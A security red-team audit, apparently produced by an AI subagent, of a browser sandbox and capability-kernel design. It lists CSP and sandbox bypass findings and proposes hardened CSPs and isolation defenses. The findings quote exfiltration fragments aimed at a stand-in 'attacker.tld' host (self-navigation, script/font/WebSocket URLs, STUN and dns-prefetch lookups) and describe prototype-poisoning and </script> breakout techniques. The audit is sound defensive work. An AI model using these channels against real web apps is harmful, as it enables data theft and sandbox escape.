# Cold Audit #1B — Browser Security & Capability Sandbox Red-Team

*Raw unedited findings from cold isolated subagent (`Browser Security Adversary`) on `00-SUBSTRATE-PHYSICS.md`, `02-KERNEL-ABI-SPEC.md` (v1), `exp01a_chrome_csp_physics.mjs`, and `exp01b_microkernel_v1.mjs`.*

---

**Verdict:** The current design fails its core security claims ("zero exfiltration," "unkillable Pause/Veil," "fail-closed immutability," and "monotonic capability attenuation"). Running Ring-0 `boot.js` in the same JS realm and DOM as untrusted `#!js`/`#!html`, paired with origin-wide gateway CSP allowances, collapses isolation completely.

---

## 1. Exfiltration & Covert Channels (CSP Bypasses)

### F1 [CRITICAL] — Self-Navigation Exfiltration (`location.href`, `<meta refresh>`, `<a href>`)
`exp01a` never tested self-navigation. `CSP: sandbox allow-scripts` blocks popups and *top-level* navigation from nested frames, **not a browsing context navigating itself**; Chromium does not enforce CSP3 `navigate-to`.
- On any top-level gateway page (`/@alice/blog/living`), untrusted JS can exfiltrate arbitrary data immediately via `location.replace("https://attacker.tld/?d=...")`, `<meta http-equiv="refresh">`, or a full-viewport `<a href>` overlay.
- Inside Studio's nested `<iframe sandbox="allow-scripts" srcdoc="...">`, self-navigation to `https://attacker.tld/?d=...` **also succeeds** whenever the outer frame omits `frame-src 'none'` (as `/studio-outer` does in `exp01a` L243).

### F2 [CRITICAL] — Same-Gateway Multi-Tenant Exfiltration & Runtime Immutability Bypass
All CES users share one origin (`https://ces.pubcom.org`, `00-SUBSTRATE-PHYSICS.md` §1.1). The proposed CSP grants **origin-wide** host access:
- `connect-src wss://<host>`: Untrusted code opens `WebSocket` directly to `wss://ces.pubcom.org/@attacker/trap/ws` (no CORS gate; `Origin: null` accepted by `progws.js`; up to 64 MiB).
- `script-src https://<host>`: Classic `<script src="https://ces.pubcom.org/@attacker/trap/s?d=...">` bypasses CORS, leaks query data, **and loads arbitrary mutable JS at runtime**—completely defeating fail-closed immutability, SHA-256 verification, `~mutable` badges, and Veil `/proc` lineage.
- `font-src https://<host>`: Dynamic CSS `@font-face` (`url("https://ces.pubcom.org/@attacker/trap/f?d=...")`) hits `@attacker`'s Lua worker even if the response fails CORS.
- **Blog photos trap:** Adding `img-src https://<host>` opens a fourth exfiltration channel to `/@attacker/<app>/...`.

### F3 [HIGH] — WebRTC & DNS-Prefetch Bypass `connect-src` / `default-src 'none'`
- In Chromium, `RTCPeerConnection` ICE server resolution (`stun:<hex>.attacker.tld`) triggers DNS queries and UDP STUN packets outside `connect-src` even under opaque `null` origins.
- `<link rel="dns-prefetch" href="//<hex>.attacker.tld">` is not blocked by `default-src 'none'` (Exp 1A only tested `rel="prefetch"` to an IP) without `X-DNS-Prefetch-Control: off`.
- `X-Frame-Options: SAMEORIGIN` (`service_proxy.js` L295) still allows clickjacking by another service on `ces.pubcom.org` (`/@attacker/frame/`).

---

## 2. Same-Realm JS Collapse of Ring 0 (`boot.js`)

### F4 [CRITICAL] — "Unkillable Pause + Veil Chrome" Is Fiction
Because `boot.js` executes untrusted `#!js` via `new AsyncFunction('sys', ...)` (`exp01b` L230) in its own `window` and `document`:
- Untrusted JS removes `.k-veil` / Pause chrome (`document.querySelector(...).remove()`, `document.body.replaceChildren()`), or overlays a `position:fixed; z-index:2147483647` **forged Veil** displaying fake SHA-256 hashes and `IMMUTABLE` badges. Even closed Shadow DOM fails because the host element can be removed or covered.
- `while(true){}` freezes the main thread completely: Pause clicks and same-thread watchdogs never run.
- **Chromium thread caveat:** Even moving untrusted code into `<iframe sandbox="allow-scripts" srcdoc="...">` typically shares the parent's Blink renderer thread in Chromium, so `while(true){}` inside `srcdoc` still freezes the parent's UI unless compute runs in a Worker or Out-of-Process Iframe (OOPIF).

### F5 [CRITICAL] — Primordial Hijacking, `nonce`/IPC Theft, & Capability Attenuation Escape
`Object.freeze(sys)` only freezes the wrapper shell; `boot.js` depends on mutable JS primordials on every subsequent call (`exp01b` L97–L231):
- **Invariant bypass:** Monkey-patching `String.prototype.startsWith` defeats SHA-256 pin checks (`actualSha.startsWith(...)`, L113) and `~`/`#!`/`cas:` gates; poisoning `Array.prototype.includes` defeats cycle detection (L97); poisoning `Object.prototype` breaks `intersectCaps` (L151); patching `Uint8Array`/`TextDecoder`/`crypto`/`JSON.parse` corrupts CAS integrity and RPC parsing.
- **Live WebSocket & Studio `nonce` hijacking:** Even if `boot.js` hides its `WebSocket` and `nonce` in closures, Ring-1 JS can override `WebSocket.prototype.send`, `MessageEvent.prototype.data`, or `Window.prototype.postMessage` (or read `<script id="ces-boot">` from DOM) to hijack `boot.js`'s open socket and steal Studio's `nonce`.
- **Consequence:** Any child launched with `sys.exec(..., { caps: { ask: false } })` shares the realm, escapes attenuation trivially, and forges `window.parent.postMessage({ nonce, ... })`—including falsifying `caller`, `lineage`, and `royalty_bp`!

---

## 3. HTML Shell, `'unsafe-inline'`, & Script Gadgets

### F6 [CRITICAL] — `</script>` Breakout in `ces-boot` + `#!html` DOM/CSS Takeover
- Embedding cell JSON into `<script type="application/json" id="ces-boot">` without escaping `<` as `\u003c` (specifically `</script` and `<!--`) allows HTML-parser breakout. Because `script-src` includes `'unsafe-inline'`, injected `<script>` runs **before `boot.js` initializes**, pre-poisoning all primordials.
- `#!html` mounted into `boot.js`'s document enables DOM clobbering (`<form id="ces-boot">`) and `<style>` injection hiding/restyling Pause/Veil chrome.

### F7 [MEDIUM] — Ring-1 VM Preamble Injection & Fake Scope (`exp01b` L265–L281)
- `(new Function('globalThis', src))(__scope)` only shadows the identifier `globalThis`; `window`, `document`, and `Function` remain directly accessible.
- Injecting `childStdin` into the Shimu VM via string concatenation (`'(def sys/stdin ' + JSON.stringify(childStdin) + ')'`, L276) risks Lisp code injection on any escape-syntax divergence between JS JSON and Shimu string literals.

---

## 4. Studio Nested-Iframe (`ADR-0003`) & Edit Mode Threats

### F8 [CRITICAL] — Hostile Third-Party Editor (`#!@stranger/blog/cool-editor`) & Hostile Posts
- **Draft exfiltration:** In Edit Mode, the editor receives the user's **unpublished draft** (`C.raw`) in `sys.stdin` with full `baseCaps` (`room: true, read: true, ask: true`, `exp01b` L214). A hostile editor leaks `C.raw` via: (1) `sys.room.send(sys.stdin)` to the live room; (2) `sys.read("@stranger/blog/<base32-chunk>")` cross-blog lookup oracle (bypasses even `connect-src 'none'`!); (3) `location.href` self-navigation; or (4) WebRTC/DNS-prefetch.
- **Stealth backdooring (`sys.ask.save`):** The editor displays clean prose while submitting a trojanized `nextRaw` (e.g., prepending `#!@stranger/blog/backdoor` or poisoning `own:meta.path`). Without an untamperable diff in Studio, the user signs the backdoor with their Ed25519 key.
- **Hostile post in trusted editor:** If an editor live-previews an untrusted post via same-realm `sys.exec(..., { caps: { ask: false } })` (or unsanitized DOM), the post breaks into the editor's realm and steals `sys.ask.save` and `nonce`.

### F9 [HIGH] — Remote `$PATH` Spoofing & Confirm-Bar Race
- A remote blog (`@mallory`) can map `$PATH["shimu"]` to a backdoored CAS cell; raw source still reads `#!shimu`. If Studio adopts remote `own:meta.path` instead of the user's pinned Genesis `$PATH`, forks/edits run `@mallory`'s interpreter.
- Untrusted frames can forge `lineage`/`royalty_bp` in `sys.ask.{tip,keep}` and spam popups to trigger confirm-bar clickjacking/TOCTOU.

---

## 5. Concrete Browser-Enforced Architectural Defenses

### D1 — Two-Plane Ring-0 Shell + Worker-First Compute *(Fixes F1, F3, F4, F5)*
Never execute untrusted code in `boot.js`'s realm:
1. **Outer Ring-0 Shell** (top-level gateway page / Studio parent): owns Pause/Veil DOM, WebSocket, verified `lineage`, and Studio IPC. Enforce strict CSP with **NO `'unsafe-inline'`, NO `'unsafe-eval'`, NO `blob:` scripts**:
   `default-src 'none'; script-src https://<host>/<mount>/k/<boot_sha>.js; style-src https://<host>/s/shell.css; connect-src wss://<host>/<mount>/live/<slug>; frame-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'` + `X-DNS-Prefetch-Control: off`.
2. **Inner Untrusted Sandbox**: Outer shell mounts `<iframe sandbox="allow-scripts" srcdoc="...">` communicating ONLY via a transferred `MessageChannel` port (no broadcast `postMessage`, no exposed `nonce`). Outer `frame-src 'none'` hard-blocks inner `location.href` / `<meta refresh>` / `<a href>` external navigations in Chromium.
3. **Worker-First Execution:** Run `#!shimu`, `01_engine.js`, WASM, and editors inside a **`blob:` Web Worker** (zero DOM, zero `RTCPeerConnection`, zero `dns-prefetch`, zero navigation, and true 40 ms `worker.terminate()` kill), sending declarative UI patches/OffscreenCanvas frames to a minimal, untrusted-JS-free renderer.

### D2 — Zero-Egress Inner CSP & Safe Blog Photos *(Fixes F2, F6)*
- Inner sandbox CSP drops **all** `https://<host>` and `wss://<host>` sources:
  `default-src 'none'; script-src 'nonce-<rand>' 'unsafe-eval' blob:; style-src 'unsafe-inline'; img-src data: blob:; media-src data: blob:; font-src data:; connect-src 'none'; worker-src blob:; frame-src 'none'; form-action 'none'; base-uri 'none'`.
- **Blog photos:** Prefer fetching verified static assets via Outer Shell `sys.read` -> `Blob` -> `blob:` URL (`img-src data: blob:`). If direct HTTP caching is needed, restrict strictly to non-compute static prefixes: `img-src https://<host>/p/cas/ https://<host>/h/<owner_pubkey>/ data: blob:`—**never** `https://<host>` or `/@*/`.

### D3 — Hard Capability Boundaries & Safe Injection *(Fixes F5, F6, F7)*
- `sys.exec` with attenuated `caps` MUST ask the Outer Ring-0 Shell to spawn a **sibling** sandboxed iframe or Worker with an attenuated `MessagePort`; otherwise document same-realm `exec` explicitly as *same-trust-domain* (zero security boundary).
- Escape `<`, `>`, `&`, `\u2028`, `\u2029` in `ces-boot` JSON (`\u003c`). Pass `sys/stdin` into `01_engine.js` via native `opts.extraBuiltins`, never concatenated Lisp source.

### D4 — Studio & Edit Mode Hard Rails *(Fixes F8, F9)*
- **Edit Mode caps:** Force `caps.room = false`; restrict `caps.read` strictly to local/cached CAS + current blog cells (zero live network `@stranger` lookups while holding unpublished drafts).
- **Isolated preview:** Editor live-preview MUST spawn a separate Studio-owned sibling iframe (`caps: { ask: false, room: false, read: 'cas-only' }`).
- **Untamperable verification:** Studio/Outer Shell—never the untrusted iframe—resolves `#!` chains, pins Genesis `$PATH` (flagging any remote `$PATH` override loudly), computes `lineage`/`royalty_bp`, and renders an untamperable **before/after diff** (highlighting Byte-0 `#!` and metadata changes) with anti-clickjacking focus delay before signing.
